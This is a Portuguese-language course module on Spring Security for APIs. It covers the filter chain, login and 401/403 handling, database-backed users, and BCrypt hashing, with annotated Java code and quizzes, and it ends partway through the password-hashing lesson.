# Fase 6 — Segurança de aplicações

Dec 20, 2026 · @Eduardo Oliveira Rodrigues Cardoso

Esta fase ensina a proteger uma API: provar quem é o usuário, decidir o que ele pode fazer e blindar a aplicação contra os ataques mais comuns. São 16 aulas com teoria, código comentado linha a linha, ataques reproduzidos e corrigidos, e um quiz ao fim de cada uma, mais uma prática guiada e um projeto de API com login, cadastro, recuperação de senha e perfis.

## Como estudar esta fase

Reserve de 4 a 6 semanas, com 1 a 2 horas por dia. Segurança é a área em que **"funcionou na minha máquina" não basta**: um erro silencioso vira vazamento de dados. A meta não é decorar configurações, e sim conseguir responder: *quem é este requisitante? como eu sei? o que ele pode fazer? e o que acontece se ele mentir?*

### Mapa da fase

| # | Aula | Pergunta que responde | Tempo |
| --- | --- | --- | --- |
| 1 | Spring Security: a cadeia de filtros | Onde o framework intercepta a requisição? | 3 dias |
| 2 | Autenticação | Como o login vira um usuário no contexto? | 3 dias |
| 3 | Usuários no banco | Como ligo a autenticação ao meu banco? | 3 dias |
| 4 | Senhas e BCrypt | Como guardo senha sem poder lê-la? | 2 dias |
| 5 | JWT: anatomia e emissão | O que há dentro do token? | 3 dias |
| 6 | Resource Server | Como valido o token em cada requisição? | 3 dias |
| 7 | Refresh e revogação | Como mantenho a sessão sem token longo? | 3 dias |
| 8 | OAuth 2.0 | Quem são os papéis e qual fluxo usar? | 3 dias |
| 9 | Authorization Code + PKCE | O que cada parâmetro do fluxo protege? | 2 dias |
| 10 | OpenID Connect | Como faço login com Google ou GitHub? | 3 dias |
| 11 | RBAC | Como organizo papéis e permissões? | 2 dias |
| 12 | Autorização de método e posse | Como impeço o usuário A de ler o dado de B? | 3 dias |
| 13 | CORS | Por que o navegador bloqueia a minha chamada? | 2 dias |
| 14 | CSRF e cookies | Quando preciso de token CSRF? | 2 dias |
| 15 | Endurecendo a API | Rate limit, cabeçalhos, segredos, auditoria | 3 dias |
| 16 | OWASP | Quais falhas mais aparecem, e como corrigir? | 4 dias |

### Versões (confira sempre a documentação)

No fim de 2026, o **Spring Boot 4.x** vem com o **Spring Security 7.x**. A maior parte do que está aqui vale também para o Spring Security 6.x (Boot 3): a configuração é por **`SecurityFilterChain` com DSL de lambdas**, e o antigo `WebSecurityConfigurerAdapter` **não existe mais**. Pontos que mudam entre versões são sinalizados com "confira". A fonte de verdade é a [documentação do Spring Security](https://docs.spring.io/spring-security/reference/).

### Dependências do projeto

| Dependência | Para quê |
| --- | --- |
| Spring Security | Autenticação, autorização, CSRF, CORS, headers |
| OAuth2 Resource Server | Validar JWT/tokens em cada requisição |
| OAuth2 Client | Login "Entrar com Google/GitHub" (tópicos 5 e 6) |
| Validation | Validar entradas (já vista na Fase 4) |
| Spring Data JPA + PostgreSQL | Guardar usuários e papéis (Fase 5) |
| Spring Security Test | Testar rotas protegidas (aprofundado na Fase 7) |

```xml
<dependency>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-security</artifactId>
</dependency>
<dependency>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-oauth2-resource-server</artifactId>
</dependency>
<dependency>
    <groupId>org.springframework.security</groupId>
    <artifactId>spring-security-test</artifactId>
    <scope>test</scope>
</dependency>
```

> Os nomes dos *starters* mudaram em alguns casos no Boot 4 (houve reorganização de módulos). Se uma dependência não resolver, gere o projeto no [Initializr](https://start.spring.io) e compare.

### Os três pilares (e um aviso)

1. **Autenticação**: provar identidade ("sou a Ana").
2. **Autorização**: verificar permissão ("Ana pode cancelar este pedido?").
3. **Proteção**: reduzir o dano de ataques (injeção, XSS, força bruta, roubo de token).

**Aviso:** segurança não é uma camada que se "liga" no fim. Ela atravessa o projeto inteiro, e **nenhum material substitui revisão de código e testes**. Os exemplos aqui são didáticos: antes de produção, leia a documentação oficial e o [OWASP ASVS](https://owasp.org/www-project-application-security-verification-standard/).

---

## 1. Spring Security: a cadeia de filtros

Adicionar uma dependência e ver a aplicação inteira exigir senha surpreende quem não conhece o mecanismo. Esta aula mostra onde o Spring Security atua e como assumir o controle.

:::analogia Analogia — a portaria do prédio
A requisição é um visitante. Antes de chegar ao apartamento (o seu controller), ela passa por uma sequência de guichês: identificação, conferência de lista, registro de entrada. Cada guichê é um **filtro**. Se um deles barra, o visitante nunca chega ao apartamento — e o morador nem fica sabendo.
:::

### O que acontece ao adicionar o starter

```xml title="pom.xml"
<dependency>
    <groupId>org.springframework.boot</groupId>
    <artifactId>spring-boot-starter-security</artifactId>
</dependency>
```

```text title="log da subida"
Using generated security password: 8f3a2c10-5b7e-4a9d-bc21-7e0f4d6a1b33

This generated password is for development use only. Your security configuration
must be updated before running your application in production.
```

Sem configurar nada, você ganha: toda rota protegida, um usuário `user` com senha aleatória, login por formulário, HTTP Basic, CSRF ligado e cabeçalhos de segurança. É a auto-configuração entregando um padrão seguro, para você substituir.

### A cadeia, por dentro

```text title="ordem aproximada dos filtros"
Requisição HTTP
   │
   ▼
FilterChainProxy  ──escolhe UMA SecurityFilterChain──┐
   │                                                  │
   ├─ DisableEncodeUrlFilter                          │
   ├─ SecurityContextHolderFilter   carrega o contexto│
   ├─ HeaderWriterFilter            cabeçalhos        │
   ├─ CorsFilter                    CORS (aula 13)    │
   ├─ CsrfFilter                    CSRF (aula 14)    │
   ├─ (filtro de autenticação)      Basic, form, JWT  │
   ├─ AnonymousAuthenticationFilter                   │
   ├─ ExceptionTranslationFilter    401 / 403         │
   └─ AuthorizationFilter           regras de acesso  │
   │                                                  │
   ▼                                                  │
DispatcherServlet → seu controller ───────────────────┘
```

:::bastidor Por que isso importa
Uma exceção lançada **dentro da cadeia** nunca chega ao seu `@RestControllerAdvice`: ela acontece antes do `DispatcherServlet`. É por isso que padronizar 401 e 403 exige configuração própria (aula 2).
:::

### A configuração moderna

```java title="src/main/java/br/com/loja/config/SecurityConfig.java"
@Configuration
@EnableWebSecurity
@EnableMethodSecurity                                   // habilita @PreAuthorize (aula 12)
public class SecurityConfig {

    @Bean
    SecurityFilterChain api(HttpSecurity http) throws Exception {
        return http
            .securityMatcher("/api/**")                 // ① esta cadeia só vale para /api/**
            .csrf(AbstractHttpConfigurer::disable)      // ② API Bearer, sem cookies (aula 14)
            .cors(Customizer.withDefaults())            // ③ usa o bean CorsConfigurationSource
            .sessionManagement(s -> s.sessionCreationPolicy(SessionCreationPolicy.STATELESS))
            .authorizeHttpRequests(a -> a
                .requestMatchers(HttpMethod.POST, "/api/auth/login", "/api/auth/cadastro").permitAll()
                .requestMatchers(HttpMethod.GET, "/api/publico/**").permitAll()
                .requestMatchers("/api/admin/**").hasRole("ADMIN")
                .anyRequest().authenticated())          // ④ negar por padrão
            .httpBasic(Customizer.withDefaults())
            .build();
    }
}
```

```anotacao
10: sem securityMatcher, a cadeia vale para tudo. Com ele, você separa API de painel.
11: desabilitar CSRF é correto em API sem cookies — e perigoso em qualquer outro caso.
13: STATELESS significa que o servidor não guarda sessão: cada requisição carrega sua credencial.
15-18: a ordem importa. Vale a PRIMEIRA regra que casar, então as específicas vêm antes.
19: `anyRequest().authenticated()` fecha a porta. Terminar com permitAll() é o erro clássico.
```

### As peças

| Peça | Papel |
| --- | --- |
| `SecurityFilterChain` | Quais filtros e quais regras valem para um conjunto de rotas |
| `Authentication` | A identidade: *principal*, *credentials*, *authorities* |
| `AuthenticationManager` | Recebe uma autenticação não confiável e devolve uma confiável |
| `AuthenticationProvider` | Sabe validar **um tipo** de credencial |
| `UserDetailsService` | Carrega o usuário pelo login |
| `PasswordEncoder` | Gera e confere hashes |
| `SecurityContextHolder` | Guarda a autenticação **da requisição atual** |
| `GrantedAuthority` | Uma permissão (`ROLE_ADMIN`, `pedido:ler`) |

### Mais de uma cadeia

```java title="src/main/java/br/com/loja/config/SecurityConfig.java"
@Bean @Order(1)
SecurityFilterChain apiChain(HttpSecurity http) throws Exception {
    http.securityMatcher("/api/**")
        .sessionManagement(s -> s.sessionCreationPolicy(SessionCreationPolicy.STATELESS))
        .csrf(AbstractHttpConfigurer::disable)
        .authorizeHttpRequests(a -> a.anyRequest().authenticated())
        .oauth2ResourceServer(o -> o.jwt(Customizer.withDefaults()));
    return http.build();
}

@Bean @Order(2)
SecurityFilterChain painelChain(HttpSecurity http) throws Exception {
    http.securityMatcher("/painel/**")
        .authorizeHttpRequests(a -> a
            .requestMatchers("/painel/login", "/css/**").permitAll()
            .anyRequest().hasRole("ADMIN"))
        .formLogin(f -> f.loginPage("/painel/login").defaultSuccessUrl("/painel", true))
        .logout(l -> l.logoutUrl("/painel/logout").logoutSuccessUrl("/painel/login?saiu"));
    return http.build();
}

@Bean @Order(3)
SecurityFilterChain restoChain(HttpSecurity http) throws Exception {
    http.authorizeHttpRequests(a -> a.anyRequest().denyAll());     // tudo que sobrou é negado
    return http.build();
}
```

:::aviso A primeira cadeia que casar é a única usada
Não há acúmulo entre cadeias. Se `/api/relatorio` cai na primeira, as regras da segunda não se aplicam. Ordem (`@Order`) é parte da configuração de segurança.
:::

### Vendo a cadeia real

```yaml title="src/main/resources/application.yml"
logging:
  level:
    org.springframework.security: DEBUG
    org.springframework.security.web.FilterChainProxy: TRACE
```

```text title="log de uma requisição"
Securing GET /api/pedidos/1
Invoking SecurityContextHolderFilter (3/12)
Invoking CorsFilter (5/12)
Invoking BearerTokenAuthenticationFilter (6/12)
Invoking AuthorizationFilter (12/12)
Secured GET /api/pedidos/1
```

### Recursos estáticos

```java title="src/main/java/br/com/loja/config/SecurityConfig.java"
@Bean
WebSecurityCustomizer ignorarEstaticos() {
    return web -> web.ignoring().requestMatchers("/favicon.ico", "/img/**", "/css/**");
}
```

:::erro `ignoring()` remove **toda** a segurança
O que é ignorado não passa por filtro nenhum — nem pelos cabeçalhos de proteção. Use só para arquivos realmente estáticos. Para o resto, `permitAll()`.
:::

:::mapa Mapa mental
Spring Security é uma **cadeia de filtros** antes do `DispatcherServlet`.
Primeiro identifica (autenticação), depois decide (autorização).
Configuração por `SecurityFilterChain` com DSL de lambdas, terminando sempre em `authenticated()` ou `denyAll()`.
Erro na cadeia não passa pelo advice: 401 e 403 precisam de tratamento próprio.
:::

```quiz
P: Por que uma exceção lançada em um filtro de segurança não chega ao `@RestControllerAdvice`?
+ Porque os filtros rodam antes do `DispatcherServlet`, que é onde o tratamento de exceções do MVC começa
- Porque o advice só trata `RuntimeException`
- Porque falta `@Order` no advice
- Porque o Spring Security desativa o advice
> Daí a existência de `AuthenticationEntryPoint` e `AccessDeniedHandler`.

P: O que acontece quando duas `SecurityFilterChain` casam com a mesma requisição?
+ Só a primeira, pela ordem de `@Order`, é aplicada
- As regras das duas se somam
- A aplicação não sobe
- Vale a mais restritiva
> Por isso a cadeia mais específica precisa vir antes da genérica.

P: Qual é o problema de terminar `authorizeHttpRequests` com `.anyRequest().permitAll()`?
+ Qualquer rota nova nasce pública, inclusive por engano
- Nenhum, desde que as rotas anteriores estejam protegidas
- Impede o uso de `@PreAuthorize`
- Desativa o CSRF
> Negar por padrão faz a rota esquecida falhar de forma visível, em vez de ficar aberta.

P: Qual é a diferença entre `web.ignoring()` e `permitAll()`?
+ `ignoring()` tira a rota da cadeia inteira; `permitAll()` a mantém, apenas sem exigir autenticação
- Nenhuma
- `permitAll()` é mais rápido
- `ignoring()` só funciona para imagens
> Com `ignoring()`, nem os cabeçalhos de segurança são aplicados àquela resposta.
```

---

## 2. Autenticação: do login ao contexto de segurança

Autenticar é responder "quem é você?". Esta aula segue o caminho completo de um login e padroniza as respostas de erro.

### Autenticação × autorização

| Conceito | Pergunta | Falha com |
| --- | --- | --- |
| **Autenticação** (*authN*) | Quem é você? | **401 Unauthorized** |
| **Autorização** (*authZ*) | O que você pode fazer? | **403 Forbidden** |

:::aviso Os nomes dos status enganam
`401 Unauthorized` significa, na prática, "não autenticado". `403 Forbidden` significa "autenticado, mas sem permissão". Devolver 403 para quem não enviou credencial confunde o cliente.
:::

### O fluxo de um login por senha

:::fluxo Do JSON ao contexto
Filtro | lê a credencial
Token | não autenticado
Manager | consulta providers
Provider | carrega e confere
Authentication | autenticado
Contexto | disponível na thread
:::

```text
1. Filtro lê usuário e senha
2. Cria UsernamePasswordAuthenticationToken (NÃO autenticado)
3. AuthenticationManager (ProviderManager) pergunta aos AuthenticationProviders
4. DaoAuthenticationProvider:
     a. UserDetailsService.loadUserByUsername(login) → UserDetails
     b. PasswordEncoder.matches(senhaDigitada, hashDoBanco)
5. Sucesso → Authentication AUTENTICADO, com authorities
6. Guardado no SecurityContextHolder
```

### Login por endpoint, com JSON

```java title="src/main/java/br/com/loja/auth/LoginRequest.java"
public record LoginRequest(@NotBlank @Email String email,
                           @NotBlank String senha) {

    @Override
    public String toString() {                      // ① nunca deixe a senha chegar ao log
        return "LoginRequest[email=%s, senha=***]".formatted(email);
    }
}
```

```java title="src/main/java/br/com/loja/auth/AuthController.java"
@RestController
@RequestMapping("/api/auth")
public class AuthController {

    private final AuthenticationManager authManager;
    private final TokenService tokens;

    public AuthController(AuthenticationManager authManager, TokenService tokens) {
        this.authManager = authManager;
        this.tokens = tokens;
    }

    @PostMapping("/login")
    public TokenResposta login(@Valid @RequestBody LoginRequest req) {
        Authentication auth = authManager.authenticate(
            UsernamePasswordAuthenticationToken.unauthenticated(req.email(), req.senha()));

        return tokens.emitir((UsuarioAutenticado) auth.getPrincipal());    // aula 5
    }
}
```

```java title="src/main/java/br/com/loja/config/SecurityConfig.java"
@Bean
AuthenticationManager authenticationManager(AuthenticationConfiguration cfg) throws Exception {
    return cfg.getAuthenticationManager();
}
```

### Padronizando 401 e 403

```java title="src/main/java/br/com/loja/config/SecurityConfig.java"
http.exceptionHandling(e -> e
    .authenticationEntryPoint((req, res, ex) -> problema(res, 401, "Não autenticado", req))
    .accessDeniedHandler((req, res, ex) -> problema(res, 403, "Acesso negado", req)));
```

```java title="src/main/java/br/com/loja/config/SecurityConfig.java"
private static void problema(HttpServletResponse res, int status, String titulo,
                             HttpServletRequest req) throws IOException {
    res.setStatus(status);
    res.setContentType(MediaType.APPLICATION_PROBLEM_JSON_VALUE);
    res.setCharacterEncoding(StandardCharsets.UTF_8.name());
    res.getWriter().write("""
        {"type":"about:blank","title":"%s","status":%d,"instance":"%s"}"""
        .formatted(titulo, status, req.getRequestURI()));
}
```

```java title="src/main/java/br/com/loja/erro/SegurancaExceptionHandler.java"
@RestControllerAdvice
class SegurancaExceptionHandler {

    @ExceptionHandler(AuthenticationException.class)
    ProblemDetail naoAutenticado(AuthenticationException ex) {
        ProblemDetail pd = ProblemDetail.forStatusAndDetail(
            HttpStatus.UNAUTHORIZED, "Credenciais inválidas");    // ① mensagem ÚNICA
        pd.setTitle("Não autenticado");
        return pd;
    }
}
```

:::erro Mensagens diferentes permitem enumerar usuários
"E-mail não cadastrado" e "senha incorreta" entregam ao atacante a lista de quem tem conta. A resposta precisa ser **idêntica** nos dois casos — inclusive no tempo de resposta, idealmente.
:::

### Lendo o usuário autenticado

```java title="src/main/java/br/com/loja/usuario/EuController.java"
@GetMapping("/api/eu")
Map<String, Object> eu(Authentication auth,
                       @AuthenticationPrincipal UsuarioAutenticado usuario) {
    return Map.of(
        "id", usuario.getId(),
        "email", auth.getName(),
        "papeis", auth.getAuthorities().stream().map(GrantedAuthority::getAuthority).toList());
}
```

```java title="src/main/java/br/com/loja/comum/ContextoUsuario.java"
@Service
public class ContextoUsuario {

    public UsuarioAutenticado atual() {
        Authentication a = SecurityContextHolder.getContext().getAuthentication();
        if (a == null || !a.isAuthenticated() || a instanceof AnonymousAuthenticationToken) {
            throw new IllegalStateException("sem usuário autenticado");
        }
        return (UsuarioAutenticado) a.getPrincipal();
    }
}
```

:::aviso O contexto é preso à thread
Em `@Async` ou `CompletableFuture`, o `SecurityContext` **não** é propagado sozinho. Use `DelegatingSecurityContextExecutor` (Fase 4, aula 15).
:::

### Eventos de autenticação

```java title="src/main/java/br/com/loja/auth/TentativasDeLogin.java"
@Component
class TentativasDeLogin {

    private static final Logger log = LoggerFactory.getLogger(TentativasDeLogin.class);
    private final UsuarioRepository repo;

    @EventListener
    @Transactional
    public void falhou(AuthenticationFailureBadCredentialsException e) {
        String email = String.valueOf(e.getAuthentication().getName());
        repo.findByEmailIgnoreCase(email).ifPresent(u -> {
            u.registrarFalha();
            if (u.getFalhasLogin() >= 10) u.bloquearPor(Duration.ofMinutes(15));
        });
        log.warn("falha de login email={}", mascarar(email));          // ① e-mail mascarado
    }

    @EventListener
    @Transactional
    public void sucesso(AuthenticationSuccessEvent e) {
        repo.findByEmailIgnoreCase(e.getAuthentication().getName()).ifPresent(Usuario::zerarFalhas);
    }

    private String mascarar(String email) {
        int at = email.indexOf('@');
        return at <= 1 ? "***" : email.charAt(0) + "***" + email.substring(at);
    }
}
```

:::mapa Mapa mental
401 é "não sei quem é você"; 403 é "sei, e você não pode".
O caminho é: filtro → token não autenticado → manager → provider → `UserDetailsService` + `PasswordEncoder` → contexto.
Mensagem de falha **única**, sempre.
Erros da cadeia precisam de `AuthenticationEntryPoint` e `AccessDeniedHandler`.
O contexto vive na thread: cuidado com código assíncrono.
:::

```quiz
P: Um cliente envia um token expirado. Qual status é o correto?
+ 401, porque a identidade não pôde ser estabelecida
- 403, porque o acesso foi negado
- 400, porque o token está malformado
- 419
> 403 é para quem está autenticado e não tem permissão. Token inválido ou expirado é falha de autenticação.

P: Por que o `record LoginRequest` sobrescreve `toString()`?
+ Porque o `toString` padrão de um record imprime todos os campos, incluindo a senha, e ele pode parar no log
- Para melhorar o desempenho da serialização
- Porque o Jackson exige
- Para validar o formato do e-mail
> Senha em log é um incidente de segurança, mesmo em log de desenvolvimento.

P: Por que login com e-mail inexistente e com senha errada devem responder exatamente igual?
+ Para impedir a enumeração de usuários cadastrados
- Para simplificar o código
- Porque o Spring não distingue os dois casos
- Para melhorar a experiência do usuário
> O Spring já ajuda: por padrão, `UsernameNotFoundException` é convertida em `BadCredentialsException`.

P: O que acontece com o `SecurityContext` dentro de um método `@Async`?
+ Não é propagado por padrão: a nova thread não enxerga o usuário autenticado
- É copiado automaticamente
- É propagado apenas se o método for `@Transactional`
- A chamada falha com exceção
> `DelegatingSecurityContextExecutor` resolve, embrulhando o executor.
```

---

## 3. Usuários no banco com `UserDetailsService`

Usuários em memória servem para o primeiro teste. Esta aula liga a autenticação ao banco da Fase 5, com papéis, bloqueio e cadastro seguro.

### As tabelas

```sql title="src/main/resources/db/migration/V20__usuarios.sql"
create table usuario (
  id            bigint       generated always as identity primary key,
  email         varchar(180) not null,
  senha_hash    varchar(100) not null,
  nome          varchar(120) not null,
  ativo         boolean      not null default true,
  token_version integer      not null default 0,        -- invalida JWTs (aula 7)
  falhas_login  integer      not null default 0,
  bloqueado_ate timestamptz,
  criado_em     timestamptz  not null default now(),
  constraint uk_usuario_email unique (email)
);

create table papel (
  id   bigint generated always as identity primary key,
  nome varchar(40) not null unique
);
insert into papel (nome) values ('ADMIN'), ('GERENTE'), ('USER');

create table usuario_papel (
  usuario_id bigint not null references usuario(id) on delete cascade,
  papel_id   bigint not null references papel(id),
  primary key (usuario_id, papel_id)
);
```

### A entidade

```java title="src/main/java/br/com/loja/usuario/Usuario.java"
@Entity
@Table(name = "usuario")
public class Usuario {

    @Id @GeneratedValue(strategy = GenerationType.IDENTITY)
    private Long id;

    @Column(nullable = false, unique = true)
    private String email;

    @Column(name = "senha_hash", nullable = false)
    private String senhaHash;                           // ① nunca a senha em texto puro

    @Column(nullable = false)
    private String nome;

    @Column(nullable = false)
    private boolean ativo = true;

    @Column(name = "token_version", nullable = false)
    private int tokenVersion = 0;

    @Column(name = "falhas_login", nullable = false)
    private int falhasLogin = 0;

    @Column(name = "bloqueado_ate")
    private Instant bloqueadoAte;

    @ManyToMany(fetch = FetchType.LAZY)
    @JoinTable(name = "usuario_papel",
        joinColumns = @JoinColumn(name = "usuario_id"),
        inverseJoinColumns = @JoinColumn(name = "papel_id"))
    private Set<Papel> papeis = new HashSet<>();

    protected Usuario() {}

    public Usuario(String email, String senhaHash, String nome, Set<Papel> papeis) {
        this.email = email; this.senhaHash = senhaHash; this.nome = nome; this.papeis = papeis;
    }

    public void registrarFalha() { this.falhasLogin++; }
    public void zerarFalhas() { this.falhasLogin = 0; this.bloqueadoAte = null; }
    public void bloquearPor(Duration d) { this.bloqueadoAte = Instant.now().plus(d); }
    public void definirSenha(String novoHash) { this.senhaHash = novoHash; }
    public void incrementarTokenVersion() { this.tokenVersion++; }
}
```

### `UserDetails` próprio, com o id

```java title="src/main/java/br/com/loja/usuario/UsuarioAutenticado.java"
public class UsuarioAutenticado implements UserDetails {

    private final Long id;
    private final String email;
    private final String senhaHash;
    private final boolean ativo;
    private final Instant bloqueadoAte;
    private final int tokenVersion;
    private final List<GrantedAuthority> authorities;

    public UsuarioAutenticado(Usuario u, List<GrantedAuthority> authorities) {
        this.id = u.getId();
        this.email = u.getEmail();
        this.senhaHash = u.getSenhaHash();
        this.ativo = u.isAtivo();
        this.bloqueadoAte = u.getBloqueadoAte();
        this.tokenVersion = u.getTokenVersion();
        this.authorities = authorities;
    }

    public Long getId() { return id; }                 // ① o que faltava: o id, sem nova consulta
    public int getTokenVersion() { return tokenVersion; }

    @Override public String getUsername() { return email; }
    @Override public String getPassword() { return senhaHash; }
    @Override public Collection<? extends GrantedAuthority> getAuthorities() { return authorities; }
    @Override public boolean isEnabled() { return ativo; }
    @Override public boolean isAccountNonLocked() {
        return bloqueadoAte == null || bloqueadoAte.isBefore(Instant.now());
    }
}
```

:::dica Por que um `UserDetails` próprio vale a pena
Com o padrão, você só tem o `username`. Toda consulta "meus pedidos" precisaria buscar o usuário de novo pelo e-mail. Carregando o id no principal, isso some.
:::

### O serviço que carrega

```java title="src/main/java/br/com/loja/usuario/UsuarioDetailsService.java"
@Service
public class UsuarioDetailsService implements UserDetailsService {

    private final UsuarioRepository repo;

    public UsuarioDetailsService(UsuarioRepository repo) { this.repo = repo; }

    @Override
    @Transactional(readOnly = true)
    public UserDetails loadUserByUsername(String email) {
        Usuario u = repo.buscarComPapeis(email)
            .orElseThrow(() -> new UsernameNotFoundException("Credenciais inválidas"));
        return new UsuarioAutenticado(u, authoritiesDe(u));
    }

    private List<GrantedAuthority> authoritiesDe(Usuario u) {
        return u.getPapeis().stream()
            .flatMap(p -> Stream.concat(
                Stream.of(new SimpleGrantedAuthority("ROLE_" + p.getNome())),
                p.getPermissoes().stream().map(x -> new SimpleGrantedAuthority(x.getNome()))))
            .map(GrantedAuthority.class::cast)
            .toList();
    }
}
```

```java title="src/main/java/br/com/loja/usuario/UsuarioRepository.java"
@Query("""
       select distinct u from Usuario u
       left join fetch u.papeis p
       left join fetch p.permissoes
       where lower(u.email) = lower(:email)
       """)
Optional<Usuario> buscarComPapeis(@Param("email") String email);
```

:::aviso Sem `join fetch`, você tem N+1 em toda requisição autenticada
Carregar papéis e permissões de forma preguiçosa dispara consultas extras a cada chamada à API. Este é o caso mais caro de N+1 (Fase 5, aula 14), porque acontece em **todas** as rotas.
:::

### Cadastro sem vazar informação

```java title="src/main/java/br/com/loja/auth/CadastroRequest.java"
public record CadastroRequest(
        @NotBlank @Email @Size(max = 180) String email,
        @NotBlank @Size(min = 12, max = 64) String senha,     // máximo por causa do BCrypt (aula 4)
        @NotBlank @Size(max = 120) String nome) {

    @Override public String toString() {
        return "CadastroRequest[email=%s, nome=%s, senha=***]".formatted(email, nome);
    }
}
```

```java title="src/main/java/br/com/loja/auth/CadastroService.java"
@Service
public class CadastroService {

    private static final Logger log = LoggerFactory.getLogger(CadastroService.class);

    private final UsuarioRepository repo;
    private final PapelRepository papeis;
    private final PasswordEncoder encoder;

    @Transactional
    public void cadastrar(CadastroRequest req) {
        Papel user = papeis.findByNome("USER").orElseThrow();
        try {
            repo.saveAndFlush(new Usuario(
                req.email().toLowerCase().trim(),
                encoder.encode(req.senha()),
                req.nome(),
                Set.of(user)));                               // ① o PAPEL vem do servidor
        } catch (DataIntegrityViolationException e) {
            log.info("tentativa de cadastro com e-mail já existente");   // ② só no log
        }
        // ③ resposta idêntica nos dois casos; a confirmação vai por e-mail
    }
}
```

```java title="src/main/java/br/com/loja/auth/AuthController.java"
@PostMapping("/cadastro")
@ResponseStatus(HttpStatus.ACCEPTED)
void cadastrar(@Valid @RequestBody CadastroRequest req) { service.cadastrar(req); }
```

:::erro Aceitar o papel vindo do cliente
`"papeis": ["ADMIN"]` no corpo do cadastro vira escalada de privilégio se o DTO aceitar esse campo. O DTO é a barreira: ele declara apenas o que o cliente pode enviar.
:::

### Troca de senha

```java title="src/main/java/br/com/loja/usuario/SenhaService.java"
@Transactional
public void trocarSenha(Long usuarioId, TrocaSenhaRequest req) {
    Usuario u = repo.findById(usuarioId).orElseThrow();

    if (!encoder.matches(req.senhaAtual(), u.getSenhaHash())) {
        throw new BadCredentialsException("Senha atual inválida");
    }
    if (encoder.matches(req.novaSenha(), u.getSenhaHash())) {
        throw new RegraDeNegocio("A nova senha deve ser diferente da atual");
    }

    u.definirSenha(encoder.encode(req.novaSenha()));
    u.incrementarTokenVersion();                      // ① invalida os JWTs antigos (aula 7)
    refreshTokens.revogarTodosDoUsuario(u.getId());
    eventos.publishEvent(new SenhaAlterada(u.getId(), u.getEmail()));   // ② avisa a vítima
}
```

:::mapa Mapa mental
`UserDetailsService` é a ponte entre o seu banco e o Spring Security.
Carregue papéis com `join fetch`: é o N+1 mais caro que existe.
Um `UserDetails` próprio com o id evita uma consulta por requisição.
Cadastro responde igual para e-mail novo e repetido; o papel vem do servidor.
Trocar a senha invalida tudo que foi emitido antes.
:::

```quiz
P: Por que carregar os papéis com `join fetch` no `UserDetailsService`?
+ Porque esse carregamento acontece em toda requisição autenticada, e o N+1 ali é o mais caro possível
- Porque papéis não podem ser preguiçosos na JPA
- Porque `UserDetails` exige coleções carregadas
- Para o cache de segundo nível funcionar
> Sem ele, cada chamada à API dispara consultas extras só para montar as authorities.

P: Qual é a vantagem de um `UserDetails` próprio com o id do usuário?
+ Evita uma consulta por requisição para descobrir o id a partir do e-mail
- Permite senhas mais longas
- Dispensa o `PasswordEncoder`
- Habilita `@PreAuthorize`
> Com `@AuthenticationPrincipal UsuarioAutenticado`, o id está disponível direto no controller.

P: Por que o cadastro responde 202 mesmo quando o e-mail já existe?
+ Para não revelar quais e-mails têm conta na aplicação
- Porque o cadastro é assíncrono
- Porque 409 não é um status válido para cadastro
- Para simplificar o cliente
> A confirmação real chega por e-mail, que só o dono da caixa recebe.

P: Depois de trocar a senha, por que incrementar `tokenVersion`?
+ Para invalidar os tokens emitidos antes da troca, inclusive os de um possível invasor
- Para forçar o usuário a fazer login em todos os dispositivos por conveniência
- Porque o BCrypt exige
- Para atualizar o cache de permissões
> Sem isso, quem roubou um token continua com acesso até ele expirar.
```

---

## 4. Senhas: hashing com BCrypt

Se o banco vazar — e bancos vazam —, a diferença entre um incômodo e um desastre está em como as senhas foram guardadas.

### As cinco regras

1. **Nunca** guarde a senha em texto puro.
2. **Nunca** use criptografia reversível: se você decifra, o atacante também.
3. **Nunca** use hash rápido (MD5, SHA-1, SHA-256 puro). Rapidez favorece quem ataca.
4. Use algoritmo **lento e adaptável**: BCrypt, Argon2 ou scrypt.
5. Nunca invente o próprio esquema.

### Por que SHA-256 não serve

```java title="src/main/java/br/com/loja/exemplo/ComparacaoDeHash.java"
String senha = "MinhaSenhaForte#2026";

var sha = MessageDigest.getInstance("SHA-256");
System.out.println(HexFormat.of().formatHex(sha.digest(senha.getBytes())));
System.out.println(HexFormat.of().formatHex(sha.digest(senha.getBytes())));
// idêntico nas duas vezes → rainbow table resolve

var bcrypt = new BCryptPasswordEncoder(12);
String h1 = bcrypt.encode(senha);
String h2 = bcrypt.encode(senha);
System.out.println(h1.equals(h2));            // false — salt diferente
System.out.println(bcrypt.matches(senha, h1)); // true
System.out.println(bcrypt.matches(senha, h2)); // true
```

:::definicao Salt e fator de custo
**Salt** é um valor aleatório único por senha, misturado antes do hash: impede *rainbow tables* e faz duas senhas iguais terem hashes diferentes. **Fator de custo** é quão caro é calcular — e pode ser aumentado com o tempo, conforme o hardware melhora.
:::

### Anatomia de um hash BCrypt

```text title="formato"
$2a$12$KIXQ0eV3xk1Tq5mG9yJ0Zu8l1b0w5q1m0k8Z3pXy8m7b2Kc4d6Jea
 │   │  └────────── salt (22 chars) + hash (31 chars) ──────────┘
 │   └── custo: 2^12 = 4096 rodadas
 └────── versão do algoritmo
```

Salt e custo ficam **dentro** do hash: você guarda uma coluna só, e cada hash sabe como se verificar.

:::aviso O limite de 72 bytes
O BCrypt considera no máximo 72 bytes da senha. Versões recentes do Spring rejeitam senhas maiores em vez de truncar silenciosamente. Valide um tamanho máximo (64 a 72) na entrada.
:::

### No Spring

```java title="src/main/java/br/com/loja/config/SegurancaConfig.java"
@Bean
PasswordEncoder passwordEncoder() {
    return new BCryptPasswordEncoder(12);       // custo medido na sua máquina
}
```

```java title="src/main/java/br/com/loja/auth/CadastroService.java"
u.definirSenha(encoder.encode(req.senha()));            // gera salt novo a cada chamada
boolean ok = encoder.matches(senhaDigitada, u.getSenhaHash());   // a única forma de conferir
```

:::erro Nunca compare hashes com `equals`
`encode` devolve valores diferentes para a mesma senha. `hashDoBanco.equals(encoder.encode(senha))` é **sempre** falso. A verificação é `matches`.
:::

### Escolhendo o custo

```java title="src/main/java/br/com/loja/infra/CalibragemBCrypt.java"
@Component
@Profile("dev")
class CalibragemBCrypt implements ApplicationRunner {

    @Override public void run(ApplicationArguments args) {
        for (int custo = 8; custo <= 15; custo++) {
            long t0 = System.nanoTime();
            new BCryptPasswordEncoder(custo).encode("senha-de-calibragem");
            System.out.printf("custo %2d → %4d ms%n", custo, (System.nanoTime() - t0) / 1_000_000);
        }
    }
}
```

```text title="saída típica"
